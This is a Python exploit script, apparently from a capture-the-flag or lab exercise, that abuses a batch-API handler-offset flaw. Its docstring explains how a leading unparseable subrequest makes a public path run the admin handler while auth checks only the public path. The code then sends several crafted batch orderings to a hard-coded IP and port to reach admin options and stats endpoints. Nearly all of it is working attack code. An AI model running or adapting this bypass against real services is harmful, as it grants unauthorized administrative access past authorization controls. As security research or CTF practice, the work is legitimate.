# -*- coding: utf-8 -*-
"""Exploit the handler-offset: make a PUBLIC path run the ADMIN handler.

Model derived from observations: handlers are appended only for parse-valid
subrequests, but the lookup index is the running count of responses. So the
request at position i runs the handler of the i-th VALID subrequest.
=> put the admin path LATER than a public path and add one parse failure up
   front, so a public request lands on the admin handler while its own path
   (public) is what the auth layer looked at.
"""
import json, time, requests, urllib3
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
PFX = "/lp-json/lp/v2"
P = PFX + "/ping"
R = PFX + "/posts"
ADM = PFX + "/admin/options"
STA = PFX + "/admin/stats"
UA = {"User-Agent": "Mozilla/5.0", "Connection": "close"}


def req(method, url, tries=3, **kw):
    last = None
    for i in range(tries):
        try:
            kw.setdefault("timeout", 25)
            h = dict(UA)
            h.update(kw.pop("headers", {}) or {})
            return requests.request(method, url, headers=h, **kw)
        except Exception as e:
            last = e
            time.sleep(1.0 * (i + 1))
    raise last


def batch(reqs, label):
    body = json.dumps({"requests": [{"path": p} if isinstance(p, str) else p for p in reqs]})
    try:
        r = req("POST", BASE + "/lp-json/lp/v2/batch", data=body,
                headers={"Content-Type": "application/json"})
        d = r.json()
        out = []
        for x in d.get("responses", []):
            b = x.get("body")
            bs = json.dumps(b, ensure_ascii=False) if not isinstance(b, str) else b
            out.append("%s:%s" % (x.get("status"), bs[:110]))
        print("%-34s | %s" % (label, " || ".join(out)))
    except Exception as e:
        print("%-34s | EXC %s" % (label, e))


print("=== candidate orderings (X = unparseable path)")
batch(["bad", P, P, ADM], "X,P,P,ADM   <- want pos2=admin")
batch(["bad", P, ADM, P], "X,P,ADM,P")
batch(["bad", R, ADM, P], "X,R,ADM,P")
batch(["bad", P, STA, P], "X,P,STA,P")
batch(["bad", P, ADM], "X,P,ADM")
batch(["bad", "bad", P, ADM, P], "X,X,P,ADM,P")
batch(["bad", R, R, ADM], "X,R,R,ADM")
batch(["bad", R, R, STA], "X,R,R,STA")

print()
print("=== baseline: what admin handler body looks like when reached as itself")
batch([ADM], "ADM alone")
batch([STA], "STA alone")
